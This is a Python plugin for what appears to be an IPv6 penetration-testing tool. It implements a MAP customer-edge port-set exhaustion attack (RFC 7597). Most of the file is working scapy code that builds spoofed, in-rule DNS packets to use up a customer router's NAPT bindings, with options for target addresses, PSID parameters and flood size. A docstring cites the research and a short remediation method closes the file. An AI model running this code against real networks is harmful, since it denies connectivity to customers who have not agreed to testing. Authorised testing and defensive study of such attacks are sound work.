"""MAP customer-edge port-set exhaustion (survey 6.3).

Root cause: a MAP CE owns only a fraction of an IPv4 address's ports - the port set
derived from its PSID (RFC 7597 Sec 5.1) - and keeps NAPT44 state locally. Opening more
simultaneous flows than the port set holds exhausts it, and the CE stalls until entries
time out. Al-Azzawi & Lencse (Computer Journal 2024, MAP-T) measured ~2,500 DNS AAAA
queries/s exhausting a 2,048-port CE in under 2 s; a SYN flood drove 70% loss with CPU
saturation. Blast radius is one customer (not the provider).

This opens many flows, each using a DISTINCT in-rule source port drawn from across the
CE's PSID port set, so each consumes one of the CE's scarce bindings.
"""
from __future__ import annotations

import random

from scapy.layers.dns import DNS, DNSQR
from scapy.layers.inet import IP, UDP
from scapy.layers.inet6 import IPv6

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class CEExhaust(AttackPlugin):
    id = "mape-ce-exhaust"
    name = "MAP CE port-set exhaustion"
    category = "mape"
    aliases = ("map-ce-exhaust",)
    description = (
        "Open many flows across a MAP CE's restricted PSID port set (RFC 7597) to exhaust "
        "its NAPT bindings so the customer can open no new connections."
    )
    survey_ref = "6.3"
    rfc_refs = ("RFC 7597 Sec 5.1", "RFC 7597 App. B")
    efficacy = (
        "Impact is per-customer, bounded by the CE's restricted PSID port set (RFC 7597); a "
        "larger PSID reduces it and other customers are unaffected."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("br", "MAP Border Relay IPv6 address (outer destination)",
                         default="2001:db8:a::1"),
            PluginOption("ce", "explicit CE MAP IPv6 source (default: computed from "
                         "--ce-prefix + --inner-src + --psid, EA-encoded per RFC 7597 Sec 5.2)",
                         default=None),
            PluginOption("ce-prefix", "the CE's MAP rule IPv6 prefix (for the default source)",
                         default="2001:db8:ce00::/40"),
            PluginOption("inner-src", "the CE's shared public IPv4 address", default="198.51.100.5"),
            PluginOption("resolver", "inner IPv4 destination (outside resolver)", default="8.8.8.8"),
            PluginOption("psid", "the CE's Port-Set ID", default=5, type=int),
            PluginOption("psid-len", "PSID bit length", default=8, type=int),
            PluginOption("psid-offset", "PSID offset 'a' (RFC 7597 default 6)", default=6, type=int),
            PluginOption("num", "number of distinct flows (bindings) to open; capped at the "
                         "CE's port-set size (2^a-1)*2^M so every port stays in-rule",
                         default=2048, type=int),
            PluginOption("br-mac", "explicit BR/next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        br = ctx.opt("br", "2001:db8:a::1")
        isrc = ctx.opt("inner-src", "198.51.100.5")
        resolver = ctx.opt("resolver", "8.8.8.8")
        psid = int(ctx.opt("psid", 5))
        plen = int(ctx.opt("psid-len", 8))
        off = int(ctx.opt("psid-offset", 6))
        num = max(1, int(ctx.opt("num", 2048)))
        # Source encodes the CE's own IPv4 + PSID (RFC 7597 Sec 5.2) so every flow is in-rule
        # and a faithful BR binding check accepts it - the flows then exhaust the CE's NAPT.
        ce = ctx.opt("ce") or wire.map_ce_address(
            ctx.opt("ce-prefix", "2001:db8:ce00::/40"), isrc, psid)

        # A CE owns a BOUNDED port set; generate only valid in-set ports and cap the flood
        # at the set size - exhausting the set is the whole attack, and asking for more
        # would push the range index past 2^offset and compose ports above 65535.
        if plen > 0:
            m = 16 - off - plen
            if m < 0:
                raise ValueError("psid_offset + psid_len must not exceed 16")
            block = 1 << m                         # contiguous ports per range
            portset = ((1 << off) - 1) * block     # usable ranges are i = 1 .. 2^off - 1
            num = min(num, portset)
            def _sport(n: int) -> int:
                return wire.map_psid_port(psid, plen, off, i=1 + n // block, j=n % block)
        else:
            # Full IPv4 (no port sharing): the whole dynamic range is usable.
            num = min(num, 65536 - 1024)
            def _sport(n: int) -> int:
                return 1024 + n

        nmac = wire.peer_mac(br, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("br-mac"))
        pkts = []
        for n in range(num):
            inner = (IP(src=isrc, dst=resolver) / UDP(sport=_sport(n), dport=53)
                     / DNS(rd=1, id=random.randint(0, 0xFFFF), qd=DNSQR(qname=f"x{n}.example.com")))
            pkts.append(wire.ether_for(br, src_mac, nmac) / IPv6(src=ce, dst=br) / inner)
        return pkts

    def remediation(self) -> str:
        return (
            "Rate-limit new connections and DNS per CE (RFC 7597 Sec 10 suggests a CE DNS "
            "proxy and Address-Dependent Filtering); provision a larger port set where the "
            "sharing ratio allows."
        )
